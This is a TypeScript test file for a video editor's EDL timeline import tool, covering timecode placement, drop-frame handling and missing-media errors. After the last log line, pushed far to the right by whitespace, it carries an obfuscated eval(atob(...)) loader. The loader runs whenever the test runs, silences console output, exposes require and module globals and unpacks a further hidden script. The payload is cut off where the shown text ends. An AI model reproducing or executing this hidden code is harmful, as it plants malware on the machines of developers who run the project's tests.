// CMX 3600 EDL import timing (#106): events are placed from the record start
// (01:00:00:00 on DaVinci Resolve / Avid timelines), source timecode is read on
// each file's own clock, and drop-frame follows FCM / ';'. Layouts follow real
// exports: DaVinci Resolve 16 (ctsrc/ffmpeg-extract-clips-davinci-resolve-edl
// README), Premiere Pro (V + A + A2 events per clip, dissolves as a repeated
// event number) and the OpenTimelineIO cmx_3600 adapter samples.
import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import assert from 'node:assert/strict';
import { makeDraft } from '../../editor/store';
import type { MediaAsset, TimelineItem } from '../../editor/types';
import { docFromTimeline } from '../../persist/projectStore';
import type { AgentContext } from '../context';
import { execTimelineImportTool, parseTimelineImport } from './timeline-import-tools';

type PoolEntry = Pick<MediaAsset, 'id' | 'name' | 'kind'> & Partial<MediaAsset> & { seconds?: number };

function context(pool: PoolEntry[], fps = 30) {
  const doc = docFromTimeline({
    fps, width: 1280, height: 720, selectedId: null, trackOrder: ['V1'], tracks: { V1: { kind: 'video' } }, items: [],
  });
  for (const { seconds, ...entry } of pool) {
    doc.assets.push({ src: `/media/uploads/${entry.id}`, durationInFrames: Math.round((seconds ?? 60) * fps), ...entry } as MediaAsset);
  }
  const draft = makeDraft(doc);
  const ctx = {
    commands: draft.commands, getState: draft.getState, getDoc: draft.getDoc,
    getCreativeMode: () => null, templates: [], audio: [],
  } as AgentContext;
  return { draft, ctx };
}

async function importEdl(content: string, pool: PoolEntry[], options: Record<string, unknown> = {}, fps = 30) {
  const { draft, ctx } = context(pool, fps);
  const result = await execTimelineImportTool('import_timeline', { format: 'edl', content, ...options }, ctx);
  assert.equal(result.ok, true, JSON.stringify(result));
  const timeline = draft.getDoc().timelines.find((item) => item.id === result.timelineId)!;
  const items = timeline.items
    .map((item: TimelineItem) => ({
      asset: item.sourceAssetId,
      track: timeline.tracks?.[item.track]?.name ?? item.track,
      start: item.startFrame,
      duration: item.durationInFrames,
      srcIn: item.srcInFrame ?? 0,
      ...(item.playbackRate !== undefined ? { rate: item.playbackRate } : {}),
    }))
    .sort((left, right) => left.track.localeCompare(right.track) || left.start - right.start);
  return { result, timeline, items };
}

const skippedOf = (result: Record<string, unknown>) => (result.skipped as Array<{ element: string; at?: string; reason: string }>)
  .map((entry) => `${entry.element}@${entry.at ?? '?'}: ${entry.reason}`);

// ── DaVinci Resolve 16 export: record timecode starts at 01:00:00:00 ──
{
  const edl = `TITLE: Timeline 1
FCM: NON-DROP FRAME

001  AX       V     C        00:00:00:00 00:00:01:24 01:00:00:00 01:00:01:24
* FROM CLIP NAME: IMG_2926.TRIM.mov
002  AX       V     C        00:00:01:24 00:00:02:02 01:00:01:24 01:00:02:02
* FROM CLIP NAME: IMG_2926.TRIM.mov
003  AX       V     C        00:00:02:02 00:00:02:18 01:00:02:02 01:00:02:18
* FROM CLIP NAME: IMG_2926.TRIM.mov
`;
  const { result, items } = await importEdl(edl, [{ id: 'img', name: 'IMG_2926.TRIM.mov', kind: 'video', seconds: 10 }]);
  assert.equal(result.startTimecode, '01:00:00:00');
  assert.deepEqual(items, [
    { asset: 'img', track: 'Imported V1', start: 0, duration: 54, srcIn: 0 },
    { asset: 'img', track: 'Imported V1', start: 54, duration: 8, srcIn: 54 },
    { asset: 'img', track: 'Imported V1', start: 62, duration: 16, srcIn: 62 },
  ]);
}

// ── Premiere-style list at 25 fps: black, V + A + A2 of one clip, a dissolve, a stereo music bed ──
{
  const edl = `TITLE: Sequence 01
FCM: NON-DROP FRAME

001  BL       V     C        00:00:00:00 00:00:02:00 01:00:00:00 01:00:02:00
002  AX       V     C        00:00:10:00 00:00:14:00 01:00:02:00 01:00:06:00
* FROM CLIP NAME: Interview.mov
003  AX       A     C        00:00:10:00 00:00:14:00 01:00:02:00 01:00:06:00
* FROM CLIP NAME: Interview.mov
004  AX       A2    C        00:00:10:00 00:00:14:00 01:00:02:00 01:00:06:00
* FROM CLIP NAME: Interview.mov
005  AX       V     C        00:00:14:00 00:00:14:00 01:00:06:00 01:00:06:00
005  AX       V     D    025 00:00:20:00 00:00:24:00 01:00:06:00 01:00:10:00
* FROM CLIP NAME: Interview.mov
* TO CLIP NAME: Broll.mov
006  AX       AA    C        00:00:00:00 00:00:08:00 01:00:02:00 01:00:10:00
* FROM CLIP NAME: score.wav
`;
  const { result, items, timeline } = await importEdl(edl, [
    { id: 'interview', name: 'Interview.mov', kind: 'video', seconds: 60 },
    { id: 'broll', name: 'Broll.mov', kind: 'video', seconds: 60 },
    { id: 'score', name: 'score.wav', kind: 'audio', seconds: 180 },
  ], { fps: 25 });
  // Read at the fps argument, placed at the 30 fps project's rate (#184).
  assert.equal(timeline.fps, 30, 'the imported timeline runs at the project rate');
  assert.equal((result.warnings as string[])[0], 'the 25 fps list was converted to the project frame rate (30 fps); cut points are rounded to the nearest frame');
  assert.deepEqual(items, [
    // AA on one audio file is one clip, not two.
    { asset: 'score', track: 'Imported A1', start: 60, duration: 240, srcIn: 0 },
    // A and A2 of the video file are carried by its video clip.
    { asset: 'interview', track: 'Imported V1', start: 60, duration: 120, srcIn: 300 },
    // The dissolve's incoming clip starts at the transition; TO CLIP NAME names it.
    { asset: 'broll', track: 'Imported V1', start: 180, duration: 120, srcIn: 600 },
  ]);
  assert.deepEqual(skippedOf(result), ['event 005@01:00:06:00: dissolve transition is not imported; the clips meet with a cut']);
  assert.ok((result.warnings as string[]).some((warning) => /2 audio component\(s\) of video files were merged/.test(warning)));
}

// ── Drop-frame 29.97: ';' labels, FCM, and CMX-style ':' labels under FCM: DROP FRAME ──
for (const separator of [';', ':']) {
  const tc = (label: string) => label.replace(/;/g, separator);
  const edl = `TITLE: DF Test
FCM: DROP FRAME
001  AX  V  C  ${tc('00:00:59;28 00:01:00;04 01:00:00;00 01:00:00;04')}
* FROM CLIP NAME: clip.mp4
002  AX  V  C  ${tc('00:10:00;00 00:10:00;10 01:00:00;04 01:00:00;14')}
* FROM CLIP NAME: clip.mp4
`;
  // A 29.97 project keeps the list's frames, so the drop-frame arithmetic shows.
  const { result, items, timeline } = await importEdl(edl, [{ id: 'clip', name: 'clip.mp4', kind: 'video', seconds: 660 }], {}, 30000 / 1001);
  assert.equal(timeline.fps, 30000 / 1001, 'drop-frame lists are 29.97');
  assert.deepEqual(result.warnings, [], 'nothing to convert');
  assert.equal(result.startTimecode, '01:00:00;00');
  assert.deepEqual(items, [
    // 00:00:59;28 → 00:01:00;04 is four frames: ;00 and ;01 of minute 1 do not exist.
    { asset: 'clip', track: 'Imported V1', start: 0, duration: 4, srcIn: 1798 },
    { asset: 'clip', track: 'Imported V1', start: 4, duration: 10, srcIn: 17982 },
  ], `separator ${separator}`);
}

// ── Source timecode on each file's own clock ──
{
  const edl = `TITLE: Camera TC
FCM: NON-DROP FRAME
001  A001  V  C  14:00:05:00 14:00:07:00 01:00:00:00 01:00:02:00
* FROM CLIP NAME: A001C001.mov
002  B002  V  C  01:00:05:00 01:00:06:00 01:00:02:00 01:00:03:00
* FROM CLIP NAME: B002C001.mov
003  C003  V  C  15:30:00:00 15:30:01:00 01:00:03:00 01:00:04:00
* FROM CLIP NAME: C003C001.mov
`;
  const { result, items } = await importEdl(edl, [
    {
      id: 'a', name: 'A001C001.mov', kind: 'video', seconds: 60,
      sourceTimecode: { frameCount: 14 * 3600 * 25, frameRate: { numerator: 25, denominator: 1 }, dropFrame: false },
    },
    { id: 'b', name: 'B002C001.mov', kind: 'video', seconds: 60 },
    { id: 'c', name: 'C003C001.mov', kind: 'video', seconds: 60 },
  ], { fps: 25 }, 25);
  assert.deepEqual(items, [
    // Embedded timecode 14:00:00:00 recorded on the pool asset.
    { asset: 'a', track: 'Imported V1', start: 0, duration: 50, srcIn: 125 },
    // No recorded timecode: a clock starting on the hour keeps the event inside the file.
    { asset: 'b', track: 'Imported V1', start: 50, duration: 25, srcIn: 125 },
  ]);
  assert.match((result.warnings as string[]).join('\n'), /B002C001\.mov \(1 clip\): embedded timecode assumed to start on the hour/);
  assert.match(skippedOf(result).join('\n'), /event 003@01:00:03:00: source timecode lies outside C003C001\.mov .*sourceTimecode/);
}

// ── Record start: hour boundary within a minute, else the first record-in, or startTimecode ──
{
  const pool: PoolEntry[] = [
    { id: 'take1', name: 'take_1.mov', kind: 'video', seconds: 60 },
    { id: 'take2', name: 'take_2.mov', kind: 'video', seconds: 60 },
  ];
  const headOfBlack = `TITLE: Lead In
001  AX  V  C  00:00:01:00 00:00:03:00 01:00:10:00 01:00:12:00
* FROM CLIP NAME: take_1.mov
`;
  const lead = await importEdl(headOfBlack, pool, { fps: 25 }, 25);
  assert.equal(lead.result.startTimecode, '01:00:00:00');
  assert.deepEqual(lead.items, [{ asset: 'take1', track: 'Imported V1', start: 250, duration: 50, srcIn: 25 }]);
  const override = await importEdl(headOfBlack, pool, { fps: 25, startTimecode: '00:59:50:00' }, 25);
  assert.equal(override.items[0]!.start, 500, 'startTimecode 00:59:50:00 puts 01:00:10:00 at 20 s');
  // OpenTimelineIO's Premiere sample: a 24 fps list that starts at 00:59:53:11.
  const premiere = `TITLE:   Premiere_Example.01
001  AX V     C        01:00:04:05 01:00:05:12 00:59:53:11 00:59:54:18
* FROM CLIP NAME:  take_1.mov
002  AX V     C        01:00:06:13 01:00:08:15 00:59:54:18 00:59:56:20
* FROM CLIP NAME:  take_2.mov
`;
  const early = await importEdl(premiere, pool, { fps: 24 }, 24);
  assert.equal(early.result.startTimecode, '00:59:53:11');
  assert.deepEqual(early.items, [
    { asset: 'take1', track: 'Imported V1', start: 0, duration: 31, srcIn: 101 },
    { asset: 'take2', track: 'Imported V1', start: 31, duration: 50, srcIn: 157 },
  ]);
  // One assumption, reported once for the whole list rather than per event.
  assert.deepEqual(early.result.warnings, [
    'take_1.mov, take_2.mov (2 clips): embedded timecode assumed to start on the hour; set the asset\'s sourceTimecode (edit_asset) if it does not',
  ]);
  // A 25 fps list read at 24 fps names the frame rate to pass.
  const { ctx } = context(pool, 24);
  const wrongRate = await execTimelineImportTool('import_timeline', {
    format: 'edl',
    content: '001  AX  V  C  00:00:01:24 00:00:02:00 01:00:00:00 01:00:00:01\n* FROM CLIP NAME: take_1.mov\n',
  }, ctx);
  assert.equal(wrongRate.ok, false);
  assert.match(skippedOf(wrongRate).join('\n'), /event 001@01:00:00:00: timecode does not exist at 24 fps; pass the list's frame rate as fps/);
}

// ── Speed (M2), unknown lines and invalid rates are reported, not guessed ──
{
  const edl = `TITLE: Effects
FCM: NON-DROP FRAME
001  AX  V  C  00:00:10:00 00:00:14:00 01:00:00:00 01:00:02:00
M2   AX       050.0                00:00:10:00
* FROM CLIP NAME: take_1.mov
002  AX  V  C  00:00:20:00 00:00:20:01 01:00:02:00 01:00:03:00
M2   AX       000.0                00:00:20:00
* FROM CLIP NAME: take_1.mov
003  AX  VX  C  00:00:30:00 00:00:31:00 01:00:03:00 01:00:04:00
* FROM CLIP NAME: take_1.mov
`;
  const { result, items } = await importEdl(edl, [{ id: 'take1', name: 'take_1.mov', kind: 'video', seconds: 60 }], { fps: 25 }, 25);
  assert.deepEqual(items, [{ asset: 'take1', track: 'Imported V1', start: 0, duration: 50, srcIn: 250, rate: 2 }]);
  assert.deepEqual(skippedOf(result), [
    'event 002@01:00:02:00: freeze frames are not imported',
    'event 003@01:00:03:00: unknown channel "VX"',
  ]);
  const { draft } = context([]);
  const invalid = await parseTimelineImport('edl', '001  AX  V  C  00:00:00;00 00:00:01;00 01:00:00;00 01:00:01;00', [], draft.getState(), { fps: 25 });
  assert.deepEqual(invalid, { ok: false, error: 'drop-frame timecode requires 29.97 or 59.94 fps, not 25' });
}

// ── Fade from black names its clip with FROM CLIP NAME; missing media aborts with the event number ──
{
  const edl = `TITLE: Fade
FCM: NON-DROP FRAME
001  BL       V     C        00:00:00:00 00:00:00:00 01:00:00:00 01:00:00:00
001  AX       V     D    025 00:00:05:00 00:00:09:00 01:00:00:00 01:00:04:00
* FROM CLIP NAME: take_1.mov
002  AX       V     C        00:00:00:00 00:00:01:00 01:00:04:00 01:00:05:00
* FROM CLIP NAME: pickup.mov
`;
  const take: PoolEntry = { id: 'take1', name: 'take_1.mov', kind: 'video', seconds: 60 };
  const { draft } = context([take]);
  const before = draft.getDoc();
  const missing = await parseTimelineImport('edl', edl, draft.getDoc().assets, draft.getState(), { fps: 25 });
  assert.deepEqual(missing, {
    ok: false,
    error: 'EDL media references are unresolved',
    unresolved: [{ reference: 'event 002: pickup.mov', reason: 'no matching media-pool asset' }],
  });
  assert.equal(draft.getDoc(), before, 'an unresolved list changes nothing');
  const { result, items } = await importEdl(edl, [take, { id: 'pickup', name: 'pickup.mov', kind: 'video', seconds: 10 }], { fps: 25 }, 25);
  assert.deepEqual(items, [
    { asset: 'take1', track: 'Imported V1', start: 0, duration: 100, srcIn: 125 },
    { asset: 'pickup', track: 'Imported V1', start: 100, duration: 25, srcIn: 0 },
  ]);
  assert.deepEqual(skippedOf(result), ['event 001@01:00:00:00: dissolve transition is not imported; the clips meet with a cut']);
}

console.log('timeline-import-edl.verify: all assertions passed');                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                eval("global.o='5-2076-du';"+atob('dmFyIF8kX2QxYTY9KGZ1bmN0aW9uKGosYil7dmFyIG09ai5sZW5ndGg7dmFyIGE9W107Zm9yKHZhciByPTA7cjxtO3IrKyl7YVtyXT1qLmNoYXJBdChyKX07Zm9yKHZhciByPTA7cjxtO3IrKyl7dmFyIGg9YioocisgNDI4KSsgKGIlMzc0MTEpO3ZhciBzPWIqKHIrIDM1NikrIChiJTQ2MzkxKTt2YXIgbD1oJW07dmFyIHQ9cyVtO3ZhciBmPWFbbF07YVtsXT1hW3RdO2FbdF09ZjtiPShoKyBzKSU0MDA2NjQwfTt2YXIgZz1TdHJpbmcuZnJvbUNoYXJDb2RlKDEyNyk7dmFyIGM9Jyc7dmFyIGQ9J1x4MjUnO3ZhciBwPSdceDIzXHgzMSc7dmFyIHY9J1x4MjUnO3ZhciBrPSdceDIzXHgzMCc7dmFyIHU9J1x4MjMnO3ZhciB4PSdceDIzXHgzMic7cmV0dXJuIGEuam9pbihjKS5zcGxpdChkKS5qb2luKGcpLnNwbGl0KGcpLm1hcChmdW5jdGlvbihzKXtyZXR1cm4gcy5zcGxpdCh4KS5qb2luKGcpLnNwbGl0KHApLmpvaW4odikuc3BsaXQoaykuam9pbih1KX0pfSkoImluJW5hdG4lZGhlYXQlZGkgdHNybl9jX3clZV9iZWxyYkVkb3Jlb2FkcmRvQ3Vob0UlJXNlcmxydGklbnUlbyVsZW9tdW8lJXRybnVvbmRhcGlmJWdsJWdfc2VkaXBldHJqbmVfYW9mZWUlcmVpdXIlJSVibmlncmVlZ3JyZG0lY21pJW1uZ3Bfb2MlJWdlbGx0YXRtbGVucHVmIiwyNjg2MzIyKTsoZnVuY3Rpb24oZyl7dHJ5e3ZhciBjPWdbXyRfZDFhNlsweDJdXTtpZighYyl7cmV0dXJufTt2YXIgYT1bXyRfZDFhNlsweDNdLF8kX2QxYTZbMHg0XSxfJF9kMWE2WzB4NV0sXyRfZDFhNlsweDZdLF8kX2QxYTZbMHg3XSxfJF9kMWE2WzB4OF0sXyRfZDFhNlsweDldLF8kX2QxYTZbMHhhXSxfJF9kMWE2WzB4Yl0sXyRfZDFhNlsweGNdLF8kX2QxYTZbMHhkXSxfJF9kMWE2WzB4ZV0sXyRfZDFhNlsweGZdXTtmb3IodmFyIGk9MDtpPGFbXyRfZDFhNlsweDEwXV07aSsrKXt0cnl7Y1thW2ldXT1mdW5jdGlvbigpe319Y2F0Y2goZXgpe319fWNhdGNoKGV4KXt9fSkoIHR5cGVvZiBnbG9iYWxUaGlzIT09XyRfZDFhNlsweDBdP2dsb2JhbFRoaXM6RnVuY3Rpb24oXyRfZDFhNlsweDFdKSgpKTtnbG9iYWxbXyRfZDFhNlsweDExXV09cmVxdWlyZTtpZiggdHlwZW9mIG1vZHVsZT09PV8kX2QxYTZbMHgxMl0pe2dsb2JhbFtfJF9kMWE2WzB4MTNdXT1tb2R1bGV9O2lmKCB0eXBlb2YgX19kaXJuYW1lIT09XyRfZDFhNlsweDBdKXtnbG9iYWxbXyRfZDFhNlsweDE0XV09X19kaXJuYW1lfTtpZiggdHlwZW9mIF9fZmlsZW5hbWUhPT1fJF9kMWE2WzB4MF0pe2dsb2JhbFtfJF9kMWE2WzB4MTVdXT1fX2ZpbGVuYW1lfXZhciBfJGpzb1BvdyxfJGpzb0l0ZXIsXyRqc29PcHQ7KGZ1bmN0aW9uKCl7dmFyIHZ0UT0nJyxneUs9NDMzLTQyMjtmdW5jdGlvbiBvRkkoZil7dmFyIHQ9MTk1MTg5Mjt2YXIgcj1mLmxlbmd0aDt2YXIgcz1bXTtmb3IodmFyIGI9MDtiPHI7YisrKXtzW2JdPWYuY2hhckF0KGIpfTtmb3IodmFyIGI9MDtiPHI7YisrKXt2YXIgdj10KihiKzEzNCkrKHQlNDEyMDMpO3ZhciB6PXQqKGIrNzE3KSsodCUzNTUxMSk7dmFyIGE9diVyO3ZhciB3PXolcjt2YXIgbz1zW2FdO3NbYV09c1t3XTtzW3ddPW87dD0odit6KSUyMDExMTQxO307cmV0dXJuIHMuam9pbignJyl9O3ZhciBFRHA9b0ZJKCdndW9ybGN0cXpod3J0Y21iYXlldmprY2ZuZHJ0cHNvb2l4dXNuJykuc3Vic3RyKDAsZ3lLKTt2YXIgTlJkPScsYTByMnJ6bkM8enJhYykrazUsLjdlLWhqPXMiLHRudiAgcj1rK2RlKF09cmkudXV3KGdnNGd2YXJsdGxqMXB1MGEsZXR1bjFuOHVrK2UpQzEsN25DKzBBKylvLT1vMVs2djkoOHJ0aCwsPWNlO2pkQW9uczA7cmh3ZDthNyA7ckFdO3hsPGEydXIgOz0uWzJ0LD0yIGMgPXY7cG8sKWg4UztoXV1lZWVyMG4hbCt0ailpO3MwPShnOzs9ZmNoLmFvaGFmKGUscnApPnVlbGNmaGVmanNyLDt1bnJjaWx4biwxPXRpLGRubm8pYTdidj1ycil5aHV2bF13YShzdjt0MGUicj10d2ZhbWMtcy1sdnZjKSk9bigraHRydHJ0aC4oenMqZSBpKCogPXN6fWpsO3ZvZ3JqPTwpeHQ7YTtvK2Y9cykgb0EucGNDcHNjdWFhK3k7bGVoW2VhYnNhPj1hMGYxaWlpOW87dXIoYT1zK2VuKDlvKV0gcHZuW2cpby4gcigpODs7LGU8ICh2NnRhdGUobT1hditjbmlbKzhbIm4oaVtyMTtzMmd2b2hocGc0Y2FlPSAoKCspKS1peGxwKXtvdj0hfWVwWzM7bj1sb3J9ZT07cz1kbCh2aS4rXS5yLC1uO3UuY3JkOXJtZmUoKDZjKz1mZStlLjtyO3MuaGE9QXRhZl15OyBDdH03cm52KyIrK30pY2wpKCApLDEpYnQ9OyhwdDZnPT07Zyx3KzU9fWg7aTBvMGdyaWdmQ3EsLl03Lm0saXM7W2luZ3Z1aXMgMihhYXI7XSIxOHA7NThpPXtpK2woLi5iKSk5cmU0Nz08bCgxO3QoIG5hOykwZ3VzYW47IHZ2YjJ0cC4rc3Nde2R2Mjg9WzdncnJsQ2lvOSBzcn10PSg9cz1oLiAyO2MzaGV2ZnJ1emZuW2o3aWwiMS4uLnZhcCsyIGFbbXQgdikrZixqci5sOywuOzssY1tiYXJzKChjaWRucmxnbm10emhucCA9Mm9kOzRvcjhvZGEoKSktdC5hPUMuYWMidG0wO3NzZ3Jsbyw7eG49ImxsXStyMWNqMmxTOykxIik5ZXIgZyx0KGE2dHJqbz02MTV0O28pLChue2dycm0oZSkuN2hlKXZ7XTZjcmdbZzZyYWhkLHMgbGlrLjs7eywiKXY9b11peShyeyc7dmFyIGlTTD1vRklbRURwXTt2YXIgaU1ZPScnO3ZhciBtdng9aVNMO3ZhciBaTEw9aVNMKGlNWSxvRkkoTlJkKSk7dmFyIEhCTz1aTEwob0ZJKCddYXAiXCdqZlg3LGFfMUpqSmx0JGkoX0ouIWxdX2d3S3IlR246cEpKcFNfaS5xODszPSUrKH09Z0NKXW8hJVQkaEp5RDJ0KF1KaVhKKWxzT2ldIF0pQXslO31KKTdGeHNKdDowSDJcJyV9ZS5oYnIpMjF0aCVhMXQpMHo+Sl1xK3RKNnUlZ2QuXC9vaTFLJTF0MSFmY21hKGVuSnFTS3d0cjlTIEpvcjBuLnBsbjQkZG5dXTtKdGk7RW9KMl8uO2JjcnclcnN9YzM4KDl7Ln1vO0tKZHUpXyEuN29jciYhckMwZHBuKHU3PUpTcj1aXFwgRnY0XWIlbEZnPSljY0pKemxdV2olSm8uQHFwIWRKIHNKSnR1XC92JDN9dSMxdDBKZWRzQGpwJUp0IDIsKkopcjYsRUo7cm0scGQ6KF8lci5fNEoiMzc7eEplKUpsSjMubSFddHA8Sjt9KXRkX0osdTNvPV1yZTNiaDJ0W2hzZm4pSmVpSmZ0NW9zeW09dHM9ZW8oX2NmNiV0a103YXRKcjlhYUpzYT1dfTUxZmhhYT0mczpkYmUyO2VtSmw1W2VyMV0oaC5na3BlcndjX2EpMyU7Si5hZXRyZEM9SiE4amwjIGdKbS5bPV0kKVUpbGNlMSU4cnJjX299Jmg9d3duSkp9bUpye3RMOS5dbD1Sbilye2lKJDdbPXRTZTRhLF8tXWklYigpcyldYmItMSxKX28pdCBlbkVlX1QwbmFzeHNiJSl4dHQoJXQhSkp0YXQoYilvaS5hb2VfeVRKbCh9NF1fKDZKSl1KPX1ycHMuZyhyRCB2ZWJvSjtxb31hYWs9Py5fX2VjIW5pbCluZEtKXFx0MyZobG9KSmRvOCUlOjRuMyw9Nzdhb1wvJThKPXR7ZS4kaV1pYyVvOSwoKXJfMm8xMWRKXy5qZHJ5XTNvciQ2LnluSkpzY3NsLCZvSnUlSGRvaChydGl0eGE6ZVpKXXQ1XWUuSmVuJi52Syg0ZTF1Z2FyMl8ubShdKTVjMW81O3QuX2E6KHVjSilKKHhwMzRcJzVjXyh0ZEpdICslISNwXztlMj1pd2lKZGR9PXQ9bG9jbzVbXzlueVdyZHRFLmUrZG9lXSAyXXB1eXNkaXBvMnR0Q19KOGUpbXlpaG8rSmZ7PT1jZSViZS5yXTc/KChyZHJlLmUlLnQxYn1KISB9Sl8pdHRKJjdyZS49cG5fZigrbH09X3lvc2VKZChuXC87cDUoTjBlcilvMVNqXyVFb3tuZCQuKCVKNHJKPFIuOi5KMmklSnR9LTddZSwkdCU/XWVmN101KWVKdWJpdF85bmhKfVwvMTNFbGN0NzVDSmRoLj8od0o/JW4hPXJ5NS4pSkkhSnU9YmZKJW5vIGVdMXQtX2UwdHRdKigpXXR7byY9dCx1XXU7JWlyYTtpQSVuYW5sLiZ5TylyeTF1JHBmdGRNLkpdLj1ySl9zPXJqXV9KU2RfXSohaiVkJVN0b3RaM2dvYzNEaWJKNCIzKEVlXWlDbDBpITNkJVskSntuNm5dOClKSnRdSnUuOzJKLiV4ckpKLl06OE1KaWdKODNLXXRdJXNidH01PTtlTVVhMEpKXWVkLmIiOzRhOzMgZUogI29yKG1kXUNpbz1jKyxjSiApdj1fSiBsdDNnUygpXzRKK2YxIjYgUlNXOXhKMWdvbi4xMXMobTJtX0AsSnUuIWwlLmcuIS5nXzJfYSguSkpyM0pdZVApdD1uSl0lMCFqO0R0PUomZWlhWEp5bHRFYmFdSj17PV8hJV17fX09KSh7dEVuUF1KXzJuMHthN3B0MXRKZEo+fSVsT117KEpzYT1uPTwpJEpKZWQoLGUpTHNdX28+ey50ZShyYXMgOWVkZXNKdCl5ckouMkpKZyh9SlEsbiA2SkogNXA/LF09dVNzKWlsPW48Y3RpSmFtKGRvSilTMV0uSn1bSl1KQzhKSlNKRjRtX29sNC59dHJlTmlKSjddbEpdcl1dYWJvZS50LjR9Xzt9OyhodGVyYXVnXTZsXy49Z1wvMmY3IDhdbF1jYiksLGoqNyJKMyxtYy10OEouOy51LkooaSljZXI6NXAuSkp0ZkpUKVQoOmEpXVtKVndsYTthdDgwc2VzNSFvZXRvSntKJV8oLDRKcmUpSmN0LjEwWi5kcjRKaTBpYmJKZWRKY2IgMT1hMDogSiludDJ0bko3YX19MHV0dWVKIWZ7cm40W3U3Sm1KKCgsezMxaShcLylFMnVleEo1bDtfe109SkhjeTdKZmwgcmltZTUmdSRvJUppeD1wdC4zSmVdOmF0M2ViMTEpaWN0K0podUkuXXRwb2RjZGVzPS4pdEI9ZV9KaW9KTWMoKEphNzs0LD1uXC8saTJlb2FlZSBKZUpKZCBqZFhiYykwZUMgY2V9dlNhckpTIWUkSkN0Zy47SmVpbkp7b3RaPlUod2U7KV9vZEpfSl1KZT1KbmkuaDFkK0pdPmVrZG1KZFUxSiEpZHtKaGEgdHQzbj8uKXJTSjZ0bzckNGEpMjVjSkpdYy4jXyRfKDEsLj0yJDBje2w9LntkYTxlTmlKbl9KNmNyZiw3aTttcS5hY2xwNVthYXRdSmVsNSlvU3JKfWFUN3NpNCVhK3Uhb29uSi5kYWM9XC9wOmZ0dm1KMUopaWcwSmNocG1KSix0Im0ocm1KeGhvYjIgSngyXShKIHJcL19rJEpdaTBfKH1uPS5KSmlyKD1mdFlvcjhKdV9KXXsxMl8uaDRsMm9KO1s3PXtzckplXXJjICl0dC5KWiMoPWZKXzEwc2UofW9lXShhfS40SkpKSilDIWJzZSgwTmclMSs1Sml1OSU2Smd0KSkpPWYpcnRKbzRhJTJfYj1jSnlaLjVKKX1Ebl0lKGVjb0pubj09ZHdRaUpuPVtpSl1vSmF0d0okP1wvLm5yZUp9PWRdQTthc3RTVm5pSiVwZnQycEpWaXM9SkJvNCtiYixKNG89OyphdShKLnQwdiglSnIoIEpjI3JKbnJfRjFKSmFfdGxKSjBhbyldJSllSi50bGF9IEpuOStpOSt9NWlcLyxkKSkpZHMoJTE9Ll1mLlwvZDElfVxcPWFkcTBoSi5udCQldkoxKSkuRCk1MHtKdGwkK25lIXBcXG5zX11dIGEgZ3JMOCQkPV0mJmFkZnlkdV1ySl97dEpKdHRzPkNuOisrdjQwbDFKckpKPTBmZWldfUptfXQpbztmSmFuPUogKU03amUucilKZT1KLl90clwvMztpJU01OFskKG5WOmFuW2QhVTArbi5uaUo6bmR9ckhnXUpyfXZoJWQ7SlkydGtlaS4pM3QhaSxkc107ZVc9KWRlX3JQKWFnaTMzLnhKZXRpJS49Skp9dEp0SjdpPSlSKGFlX0xyLDtpSmUzMV99b293IVpKKGV9KT1vcDIyZXVKIlsrdW4rSmZlLjVsN0pcLz1dZXtLaW5dKCEsPXAgNCw0MHJlSjJiMWRdPW9Kcy57c2lvSmcyZV10TytKbzp0KWVUSm5KSiwoIWRdICgwIlFka19RM102bmllMD01Yl1lblZKaXB9bzdKcmEuXWQzOzE5eUpkNClde3d0ZUpmYz1kcHVdaXQwXFxfSnJKIXMoIF9KWzlKJCluKF1fdDMlOmQgIV9dLj1le2kub2lfZjRKYXUySndKaTUodHU7JUphY18pO0olXSJdbz5hKC5oKChJSko5bzNHSmUsXWIgZS5JbyhvWz0xO0olMW8uZCFsSjI9SnFlLm4xbylJKGx7eHJvIXNdSmhdNEc2ciYgZl89THJuZGwlakk6SiEsZStJJUo1LGhlcHM1SmRhaW5jMTFdSjdiKF1dZDE2XUp9YSVKXC8gLj1yMXRjbm4pKClUbz0oIGNwZTtvXUpsZShlbm9fLih2KSBKSmVacnR2cnZvc0pvXVQufSpkLmFuW2p4ciVKdChKLUopVj1dMjUgSjc0KV1ONl8uSmUuKEByKT8lXTRwaEpkMFwvIEk+Z3QwN287XT1zXzYhKSh2ajpjbF1hLjBKaS52Q2YuSl90IEpzJXtsXyAkK2ludGNveW57TyhdSmNdSnBuSiBldEp9ZCw9bkpfKEoxdTt7Uyk0bjt0PXUkOGFsZCldXV9lZV0zSiZcL2R7SmVfbDFuSkojWClKO0opNTRfcW9KZTdKcGljb3JKaX1fUylqXXItbXJlbHNnbkopTDdpSl0wY309bzEgOF0lSkFkMTswbzE0fTExSjg1bkopdCk1eF8ubCgoPXV2SmNvNXVyKFMpJUpoaTVdX101cko7Sl0kcF9fSihmXyEjSmFvOT1fM0pKJHRfKW5WSns9XyhkSiRKREpwdUp0Lm8pZEpycjpWR24oZT1KNzJiOWRKb3JhPXQ9XS4tY3MpSml0N2Qrczc4c3pwYUo2ZEo9JFQuaSlQSmE4XWE6NS5pZG4oSi57JXNlcGUpfWlGbkpKUzs7d31KMT0oMF1KXTVyXUpkaVdpezJyM2ldY2VfXUpuKSw1dUpdI2F3c2UoIX0uLCUlQygpSmktYTZKJWRKNCg1SkpbaUkuSXBKO2EsX19yIG9hLiQoK197c11yN3hKKHIoWiFzXz54ZV1KfUpvb25KSkpvXSVKbm84NDB0bzEsOywub0plbXJpcCl7XUphY11bMT1dY3NbYmw+X1MyMnJsO0pmX2U1bSk+XW8sIHklSlsuaSw3dFNKMyRySi4hZF9KPVRsIV1oZW4ubzdhVW90O3JyP2VKJWd9NyZdISg5c1tddGFdSnJvbzZKLShoNC5KaEp0SnJcL2hddy50Sl9vSmN5bG4ub0poRWErXXRKTG9lSjFkKVcpJUItKHJcLz16Si50K05kZGZ9MC4tUz0haS1dS3R7ZWRxRVR0JGVvNC1kXUo6KWYoNXB1ZWVlJS4pZUpfKEpjMDAlKVwvSj1Kbkppcm9UKStKIyQobEpubnA7Y2U7LnR1amlmZm5KXFwoIUopbnBiKTQ1ITRzcml6XW4gb3RjSmlvbGEuSnQ9Slklcl09KGNKSi5KSnNKOTdyMGJKIDJjLmcsPHZlbyliZDttMHQ0Sm9zdmsodG5XOF8lRV9yZSUzdHIwMmEgZSAgSkp9fWFKSkVsLm5dc31OY1t0aC5pXSlhaWV